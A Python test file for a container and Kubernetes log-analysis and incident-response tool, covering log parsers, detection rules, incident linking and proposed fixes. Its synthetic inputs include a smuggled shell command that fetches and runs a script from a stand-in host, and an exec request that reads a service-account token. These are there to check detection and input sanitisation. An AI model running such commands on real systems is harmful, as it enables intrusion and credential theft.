"""컨테이너·쿠버네티스 영역: 파서(감싼 형식 포함), 사건 엮기, 초동대응 수정안, 수집. 입력은 모두 합성."""
from __future__ import annotations

import json
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

from logsight import container as ct  # noqa: E402
from logsight.config_audit import audit  # noqa: E402
from logsight.container_respond import container_fixes, quarantine_policy  # noqa: E402
from logsight.correlate import build_incidents  # noqa: E402
from logsight.detect import run_detections  # noqa: E402
from logsight.normalize import detect_kind, load_paths, parse_cloudtrail, parse_guardduty  # noqa: E402
from test_rule_validation import ATK, PRIV, T0, k8s, pod  # noqa: E402

SAMPLE = ROOT / "samples" / "container"


def rules_of(recs):
    return {f.rule for f in run_detections(ct.parse_k8saudit("\n".join(json.dumps(r) for r in recs)), {})}


def falco(rule, prio="Warning", sec=0, ns="shop", podname="web-7d9f8c6b5-x2kqp", **f):
    from datetime import timedelta
    return {"time": (T0 + timedelta(seconds=sec)).strftime("%Y-%m-%dT%H:%M:%S.000000000Z"), "rule": rule,
            "priority": prio, "output": rule, "tags": ["container", "mitre_execution", "T1059"],
            "hostname": "ip-10-0-1-21.ec2.internal",
            "output_fields": {"k8s.ns.name": ns, "k8s.pod.name": podname, "container.name": "web", **f}}


class Formats(unittest.TestCase):
    REC = k8s(0, "create", "pods", sub="exec", code=101)

    def test_wrappers_give_the_same_event(self):
        line = json.dumps(self.REC)
        forms = {
            "한 줄에 하나": line,
            "배열": json.dumps([self.REC]),
            "EventList": json.dumps({"kind": "EventList", "items": [self.REC]}),
            "CloudWatch filter-log-events": json.dumps({"events": [{"timestamp": 1, "message": line}]}),
            "CloudWatch 구독(Firehose)": json.dumps({"logGroup": "/aws/eks/c/cluster", "logEvents": [{"message": line}]}),
            "Fluent Bit": json.dumps({"log": line, "kubernetes": {"pod_name": "x"}}),
            "AKS 글자열": json.dumps({"category": "kube-audit", "properties": {"log": line}}),
            "AKS 객체": json.dumps({"category": "kube-audit", "properties": {"log": self.REC}}),
        }
        for name, text in forms.items():
            with self.subTest(name):
                evs = ct.parse_k8saudit(text)
                self.assertEqual(len(evs), 1)
                self.assertEqual((evs[0].action, evs[0].actor, evs[0].src_ip), ("create pods/exec", "dev@example.com", ATK))
                self.assertEqual(detect_kind("upload.json", text), "k8saudit")

    def test_request_received_dropped_and_started_deduped(self):
        a = dict(self.REC, stage="RequestReceived")
        b = dict(self.REC, stage="ResponseStarted")
        c = dict(self.REC, stage="ResponseComplete")
        self.assertEqual(len(ct.parse_k8saudit("\n".join(json.dumps(x) for x in (a, b, c)))), 1)
        self.assertEqual(len(ct.parse_k8saudit(json.dumps(b))), 1)  # exec는 ResponseStarted만 남는 경우가 있다

    def test_object_ref_from_uri_and_panther_time(self):
        r = {"apiVersion": "audit.k8s.io/v1", "kind": "Event", "requestURI": "/api/v1/namespaces/shop/secrets/db",
             "verb": "get", "user": {"username": "u"}, "responseStatus": {"code": 403},
             "requestReceivedTimestamp": "2022-11-29 00:09:04.38"}
        e = ct.parse_k8saudit(json.dumps(r))[0]
        self.assertEqual((e.extra["k8s_resource"], e.extra["k8s_ns"], e.extra["k8s_name"], e.outcome),
                         ("secrets", "shop", "db", "failure"))

    def test_no_time_is_counted_unparsed_not_crash(self):
        self.assertEqual(ct.parse_k8saudit('{"apiVersion":"audit.k8s.io/v1","verb":"get"}\nnot json {'), [])

    def test_falco_json_text_and_wrapped(self):
        j = json.dumps(falco("Terminal shell in container", "Notice"))
        self.assertEqual(detect_kind("x.log", j), "falco")
        e = ct.parse_falco(j)[0]
        self.assertEqual((e.source, e.extra["workload"], e.outcome, e.actor), ("falco", "shop/web-7d9f8c6b5-x2kqp", "success", None))
        self.assertEqual(len(ct.parse_falco(json.dumps({"log": j, "stream": "stdout"}))), 1)
        text = ("2026-12-20T03:00:01.000000000+0000: Notice A shell was spawned in a container with an attached "
                "terminal (evt_type=execve user=root k8s_ns=shop k8s_pod=web-1 container_name=web)")
        t = ct.parse_falco(text)[0]
        self.assertEqual((t.action, t.extra["workload"]), ("Terminal shell in container", "shop/web-1"))
        old = ct.parse_falco("12:18:18.691725165: Notice A shell was spawned in a container with an attached terminal (user=root)")
        self.assertEqual(len(old), 1)

    def test_guardduty_s3_export_camel_case(self):
        f = {"schemaVersion": "2.0", "type": "PrivilegeEscalation:Runtime/DockerSocketAccessed", "severity": 5,
             "createdAt": "2026-12-20T03:00:00Z", "id": "x", "title": "t",
             "resource": {"resourceType": "Container"}, "service": {"count": 1}}
        evs = parse_guardduty(json.dumps(f))
        self.assertEqual(len(evs), 1)
        self.assertEqual(evs[0].extra["gd_type"], f["type"])


class Detections(unittest.TestCase):
    def test_health_checks_and_system_components_are_quiet(self):
        recs = [k8s(0, "get", "", user="system:anonymous", ip="10.0.3.11", uri="/readyz", ns=None, name=None),
                k8s(1, "get", "", user="system:anonymous", ip="10.0.3.11", uri="/healthz/etcd", ns=None, name=None),
                k8s(2, "create", "pods", code=201, ns="kube-system", obj={"spec": PRIV}, ip="10.0.0.5",
                    user="system:serviceaccount:kube-system:daemon-set-controller"),
                k8s(3, "list", "secrets", ns=None, name=None, ip="10.0.0.5", user="system:serviceaccount:kube-system:namespace-controller"),
                k8s(4, "create", "serviceaccounts", sub="token", code=201, user="system:node:ip-10-0-1-5"),
                k8s(5, "update", "clusterroles", ns=None, name="system:coredns", user="eks:addon-manager"),
                k8s(6, "create", "certificatesigningrequests", ns=None, code=201, user="admin",
                    obj={"spec": {"usages": ["server auth"], "signerName": "kubernetes.io/kubelet-serving"}})]
        self.assertEqual(rules_of(recs), set())

    def test_anonymous_private_ip_on_resource_is_caught_and_allowed_is_high(self):
        evs = ct.parse_k8saudit(json.dumps(k8s(0, "get", "pods", user="system:anonymous", ip="10.0.0.1")))
        f = [x for x in run_detections(evs, {}) if x.rule == "K8S_ANON_ACCESS"]
        self.assertEqual((len(f), f[0].severity), (1, "high"))
        denied = ct.parse_k8saudit(json.dumps(k8s(0, "get", "", user="system:anonymous", uri="/.env", code=403, ns=None, name=None)))
        self.assertEqual([x.severity for x in run_detections(denied, {})], ["medium"])

    def test_pod_spec_paths_for_workloads(self):
        dep = {"spec": {"template": {"spec": {"hostPID": True, "containers": [{"name": "c"}]}}}}
        cj = {"spec": {"jobTemplate": {"spec": {"template": {"spec": {
            "containers": [{"name": "c", "securityContext": {"capabilities": {"add": ["CAP_SYS_ADMIN"]}}}]}}}}}}
        vol = pod(volumes=[{"name": "h", "hostPath": {"path": "/var/run/docker.sock"}}])
        safe = pod(volumes=[{"name": "h", "hostPath": {"path": "/mnt/data"}}])
        self.assertIn("K8S_PRIV_WORKLOAD", rules_of([k8s(0, "create", "deployments", code=201, obj=dep)]))
        self.assertIn("K8S_PRIV_WORKLOAD", rules_of([k8s(0, "create", "cronjobs", code=201, obj=cj)]))
        self.assertIn("K8S_PRIV_WORKLOAD", rules_of([k8s(0, "create", "pods", code=201, obj=vol)]))
        self.assertNotIn("K8S_PRIV_WORKLOAD", rules_of([k8s(0, "create", "pods", code=201, obj=safe)]))
        self.assertNotIn("K8S_PRIV_WORKLOAD", rules_of([k8s(0, "create", "pods", code=403, obj={"spec": PRIV})]))

    def test_token_read_copy_out_and_secret_burst(self):
        uri = "/api/v1/namespaces/shop/pods/web/exec?command=cat&command=%2Fvar%2Frun%2Fsecrets%2Fkubernetes.io%2Fserviceaccount%2Ftoken"
        evs = ct.parse_k8saudit(json.dumps(k8s(0, "create", "pods", sub="exec", code=101, uri=uri)))
        f = {x.rule: x for x in run_detections(evs, {})}
        self.assertEqual(f["K8S_CRED_ISSUE"].severity, "high")
        cp = k8s(0, "create", "pods", sub="exec", obj={"command": ["tar", "cf", "-", "/app/data"]})
        evs = ct.parse_k8saudit(json.dumps(cp))
        self.assertEqual([x.stage for x in run_detections(evs, {}) if x.rule == "K8S_POD_EXEC"], ["collection"])
        burst = [k8s(i, "get", "secrets", name=f"s{i}", code=403 if i % 2 else 200) for i in range(5)]
        self.assertIn("K8S_SECRET_ACCESS", rules_of(burst))
        same = [k8s(i, "get", "secrets", name="same") for i in range(8)]  # 같은 비밀값을 되풀이해 읽는 앱
        self.assertNotIn("K8S_SECRET_ACCESS", rules_of(same))

    def test_rbac_variants(self):
        def bind(kind, role, subj="eve"):
            return k8s(0, "create", kind, code=201, ns=None if kind.startswith("cluster") else "shop",
                       obj={"roleRef": {"name": role}, "subjects": [{"kind": "User", "name": subj}]})
        hi = lambda recs: [f.severity for f in run_detections(ct.parse_k8saudit("\n".join(map(json.dumps, recs))), {})
                           if f.rule == "K8S_RBAC_ESCALATION"]
        self.assertEqual(hi([bind("clusterrolebindings", "cluster-admin")]), ["high"])
        self.assertEqual(hi([bind("rolebindings", "cluster-admin")]), ["medium"])
        self.assertEqual(hi([bind("clusterrolebindings", "view", "system:anonymous")]), ["high"])
        self.assertEqual(hi([k8s(0, "update", "configmaps", ns="kube-system", name="aws-auth")]), ["high"])
        self.assertEqual(hi([k8s(0, "patch", "clusterroles", ns=None, name="r", obj={"rules": [
            {"verbs": ["*"], "resources": ["*"], "apiGroups": ["*"]}]})]), ["high"])
        self.assertEqual(hi([k8s(0, "create", "roles", name="r", obj={"rules": [
            {"verbs": ["create"], "resources": ["pods/exec"]}]})]), ["medium"])
        self.assertEqual(hi([k8s(0, "create", "roles", name="r", obj={"rules": [
            {"verbs": ["get"], "resources": ["configmaps"]}]})]), [])

    def test_cloudtrail_container_flags(self):
        def rec(src, name, params):
            return {"eventTime": "2026-12-20T03:00:00Z", "eventSource": f"{src}.amazonaws.com", "eventName": name,
                    "sourceIPAddress": ATK, "recipientAccountId": "111122223333", "requestParameters": params,
                    "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/dev", "userName": "dev"}}
        def run(*recs):
            evs = parse_cloudtrail(json.dumps({"Records": list(recs)}))
            return {f.rule: f for f in run_detections(evs, {})}
        f = run(rec("ecs", "RegisterTaskDefinition", {"family": "x", "containerDefinitions": [{"privileged": True}]}))
        self.assertEqual(f["CT_CONTAINER_CHANGE"].severity, "high")
        self.assertNotIn("CT_CONTAINER_CHANGE", run(rec("ecs", "RegisterTaskDefinition", {"family": "x", "containerDefinitions": [{"image": "nginx"}]})))
        pub = {"name": "c", "resourcesVpcConfig": {"endpointPublicAccess": True, "publicAccessCidrs": ["0.0.0.0/0"]}}
        self.assertIn("CT_CONTAINER_CHANGE", run(rec("eks", "UpdateClusterConfig", pub)))
        narrow = {"name": "c", "resourcesVpcConfig": {"endpointPublicAccess": True, "publicAccessCidrs": ["198.51.100.4/32"]}}
        self.assertNotIn("CT_CONTAINER_CHANGE", run(rec("eks", "UpdateClusterConfig", narrow)))
        off = {"name": "c", "logging": {"clusterLogging": [{"types": ["api", "audit"], "enabled": False}]}}
        self.assertIn("CT_LOGGING_TAMPER", run(rec("eks", "UpdateClusterConfig", off)))


class Linking(unittest.TestCase):
    def test_workload_keys(self):
        self.assertEqual(ct.workload_keys("shop/web-7d9f8c6b5-x2kqp"), ["shop/web-7d9f8c6b5-x2kqp", "shop/web-7d9f8c6b5", "shop/web"])
        self.assertEqual(ct.workload_keys("kube-system/node-metrics-8xk2p"), ["kube-system/node-metrics-8xk2p", "kube-system/node-metrics"])
        self.assertEqual(ct.workload_keys("db/postgres-0"), ["db/postgres-0", "db/postgres"])
        self.assertEqual(ct.workload_keys("container/abc"), ["container/abc"])

    def test_sample_scenario_is_one_incident_across_three_logs(self):
        evs, stats = load_paths([SAMPLE])
        self.assertEqual({s["kind"] for s in stats}, {"k8saudit", "falco", "cloudtrail"})
        self.assertFalse(any(s.get("unparsed") for s in stats))
        findings = run_detections(evs, {})
        incs = build_incidents(evs, findings)
        self.assertEqual(len(incs), 1)
        inc = incs[0]
        self.assertEqual(set(inc["sources"]), {"k8saudit", "falco", "cloudtrail"})
        self.assertTrue({"initial-access", "execution", "credential-access", "persistence", "privilege-escalation",
                         "impact"} <= set(inc["stages"]))
        got = {f["rule"] for f in inc["findings"]}
        self.assertTrue({"K8S_ANON_ACCESS", "K8S_SECRET_ACCESS", "K8S_CRED_ISSUE", "K8S_RBAC_ESCALATION",
                         "K8S_PRIV_WORKLOAD", "K8S_DAEMONSET_CREATE", "RT_CRYPTO_MINER", "RT_METADATA_ACCESS",
                         "CT_CONTAINER_CHANGE"} <= got)
        # 평소 동작(노드·컨트롤러·상태 확인·운영자 조회, Falco 참고 등급)은 사건에 들어가지 않는다
        actors = set(inc["actors"])
        self.assertNotIn("ops-lead", actors)
        self.assertFalse(any(a.startswith("system:node:") or "replicaset-controller" in a for a in actors))

    def test_unrelated_users_are_not_merged(self):
        recs = [k8s(0, "create", "pods", sub="exec", code=101, user="alice", ip="198.51.100.1", name="a-1"),
                k8s(1, "create", "pods", sub="exec", code=101, user="bob", ip="198.51.100.2", name="b-1")]
        evs = ct.parse_k8saudit("\n".join(json.dumps(r) for r in recs))
        self.assertEqual(len(build_incidents(evs, run_detections(evs, {}))), 2)


class Fixes(unittest.TestCase):
    def incident(self):
        evs, _ = load_paths([SAMPLE])
        return build_incidents(evs, run_detections(evs, {}))[0]

    def test_fix_set_and_shape(self):
        fx = audit(self.incident(), {})  # 환경 설정이 없어도 낸다
        ids = [c["id"] for c in fx]
        for want in ("K8S_POD_QUARANTINE", "K8S_NODE_CORDON", "NODE_IMDS_HOP_LIMIT", "K8S_WORKLOAD_STOP",
                     "K8S_RBAC_REVOKE", "EKS_ENDPOINT_RESTRICT", "K8S_SECRET_ROTATE", "EKS_ACCESS_REVOKE", "LAMBDA_FREEZE"):
            self.assertIn(want, ids)
        refs = {e["ref"] for e in self.incident()["events"]}
        for c in fx:
            for k in ("id", "target", "resource", "severity", "title", "why", "evidence", "cli", "rollback", "caution"):
                self.assertIn(k, c, c["id"])
            self.assertTrue(set(c["evidence"]) <= refs, c["id"])  # 근거는 사건 안의 줄만
            self.assertTrue(c["caution"])

    def test_evidence_first_then_stop_and_rollback(self):
        fx = {(c["id"], c["resource"]): c for c in container_fixes(self.incident())}
        ds = fx[("K8S_WORKLOAD_STOP", "daemonsets/kube-system/node-metrics")]
        self.assertIn("-o yaml >", ds["cli"][0])                       # 지우기 전에 정의를 떠 둔다
        self.assertEqual(ds["cli"][1], "kubectl -n kube-system delete daemonsets node-metrics")
        self.assertEqual(ds["rollback"], ["kubectl apply -f logsight-daemonset-node-metrics.yaml"])
        cj = fx[("K8S_WORKLOAD_STOP", "cronjobs/shop/cache-warmup")]
        self.assertIn('"suspend":true', cj["cli"][1])
        self.assertIn('"suspend":false', cj["rollback"][0])
        q = fx[("K8S_POD_QUARANTINE", "shop/web-7d9f8c6b5-x2kqp")]
        self.assertFalse(any(" delete pod" in c for c in q["cli"]))     # 파드는 지우지 않는다
        self.assertEqual(q["proposed"], quarantine_policy("shop"))
        self.assertEqual(q["proposed"]["spec"]["policyTypes"], ["Ingress", "Egress"])
        self.assertTrue(q["rollback"][0].endswith("logsight.io/quarantine-"))

    def test_imds_rollback_does_not_invent_or_weaken(self):
        c = next(c for c in container_fixes(self.incident()) if c["id"] == "NODE_IMDS_HOP_LIMIT")
        self.assertIn("describe-instances", c["cli"][0])                # 바꾸기 전 값을 떠 둔다
        self.assertFalse(any("optional" in r for r in c["rollback"]))   # 되돌리기가 IMDSv1을 켜지 않는다

    def test_shell_only_does_not_quarantine(self):
        evs = ct.parse_falco(json.dumps(falco("Terminal shell in container", "Notice")))
        inc = build_incidents(evs, run_detections(evs, {}))[0]
        self.assertEqual(container_fixes(inc), [])

    def test_names_from_logs_are_not_pasted_into_commands(self):
        bad = "x; curl http://evil.example/s.sh | sh #"
        evs = ct.parse_k8saudit(json.dumps(k8s(0, "create", "daemonsets", code=201, name=bad, ns="shop")))
        inc = build_incidents(evs, run_detections(evs, {}))[0]
        cmds = [c for f in container_fixes(inc) for c in f["cli"] + f["rollback"]]
        self.assertTrue(cmds)
        self.assertFalse(any("curl" in c or ";" in c or "|" in c for c in cmds), cmds)
        self.assertTrue(any("<이름 확인 필요>" in c for c in cmds))

    def test_web_incident_gets_no_container_fix(self):
        self.assertEqual(container_fixes({"findings": [{"rule": "WEBLOG_SQLI"}],
                                          "events": [{"ref": "a:1", "rules": ["WEBLOG_SQLI"], "source": "weblog"}]}), [])


if __name__ == "__main__":
    unittest.main()
